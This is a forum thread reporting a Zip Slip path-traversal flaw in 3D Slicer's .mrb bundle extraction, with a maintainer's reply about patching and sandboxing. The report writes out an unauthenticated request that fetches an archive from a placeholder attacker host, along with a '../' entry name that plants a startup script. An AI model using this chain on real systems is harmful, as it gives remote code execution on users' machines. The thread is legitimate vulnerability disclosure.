---
topic_id: 49234
title: "Zip Slip in scene-bundle (.mrb) extraction leads to arbitrary file write and code execution"
date: 2026-12-03
url: https://discourse.slicer.org/t/49234
last_bumped: 2026-12-03T18:27:55.632Z
---

# Zip Slip in scene-bundle (.mrb) extraction leads to arbitrary file write and code execution

**Topic ID**: 49234
**Date**: 2026-12-03
**URL**: https://discourse.slicer.org/t/zip-slip-in-scene-bundle-mrb-extraction-leads-to-arbitrary-file-write-and-code-execution/49234

---

## Post #1 by @Ben_Mauldin (2026-12-03 16:35 UTC)

<p>Hello Slicer security team,</p>
<p>I am a security researcher reporting an arbitrary code execution issue in the WebServer module.<br>
I verified it end-to-end against the official 5.12.4 Linux release and confirmed the vulnerable code is present on the current main.</p>
<p><strong>Summary.</strong> With the WebServer running, a single unauthenticated request:</p>
<p>POST /slicer/mrml?url=<a href="http://attacker/evil.mrb&amp;filetype=SceneFile">http://attacker/evil.mrb&amp;filetype=SceneFile</a></p>
<p>makes Slicer fetch an attacker-hosted .mrb and load it as a scene via vtkMRMLApplicationLogic::OpenSlicerDataBundle.<br>
That extractor writes each archive entry to extractDir + entry_name with no containment, so a crafted entry_name, e.g.:</p>
<p>“../” * N + home//.slicerrc.py</p>
<p>escapes the extraction directory and plants ~/.slicerrc.py, which is the per-user startup script Slicer executes at every GUI launch.<br>
The result is arbitrary code execution as the Slicer user on the next launch.<br>
The chain achieves arbitrary code execution through /slicer/mrml <strong>without touching the off-by-default /exec route</strong>.</p>
<p><strong>Relevance to your security policy.</strong> This finding appears relevant to your security policy that Slicer does not store code<br>
in data files that is executed automatically when the file is opened. The arbitrary write to ~/.slicerrc.py and subsequent<br>
execution on startup fits this criterion.</p>
<p>The root cause is the uncontained archive extraction in OpenSlicerDataBundle and the underlying vtkArchive wrapper.</p>
<p>Affected versions were found to be 5.2.0 through 5.12.4 and current main.</p>
<p>I tested and verified this issue on my own local instance. Should this issue be of interest, I am happy to provide supporting<br>
material including screen recordings and additional information.</p>
<p>Thank you for your work on Slicer,<br>
Ben Mauldin<br>
<a href="https://benmauldin.com/">https://benmauldin.com/</a></p>
<p>(Attachment slicer-report.txt is missing)</p>

---

## Post #2 by @pieper (2026-12-03 17:59 UTC)

<p>Hi -</p>
<p>Thanks for pointing this out.  We do want to take practical steps to eliminate gaping security issues.  Perhaps you can suggest a PR that would cut off this path?</p>
<p>That said, we aren’t in a position to find and patch every possible issue, rather we should take it as a given that there are many known and unknown issues since Slicer aims for research flexibility and functionality.</p>
<p>Perhaps we can make <a href="https://github.com/Slicer/Slicer/security/policy">our security position</a> and disclaimers more clear.  Or perhaps we could provide ideas for best practices that would rely on VMs and sandboxes so that malicious behavior has limited scope by design.</p>

---

## Post #3 by @Ben_Mauldin (2026-12-03 18:27 UTC)

<p>Hi -</p>
<p>Thank you for getting back to me. Certainly, I will work on a solution and propose a PR.</p>
<p>Yes, I believe suggesting sandboxing in some way would be a strong addition to the security policy.</p>
<p>Best,<br>
Ben Mauldin</p>

---
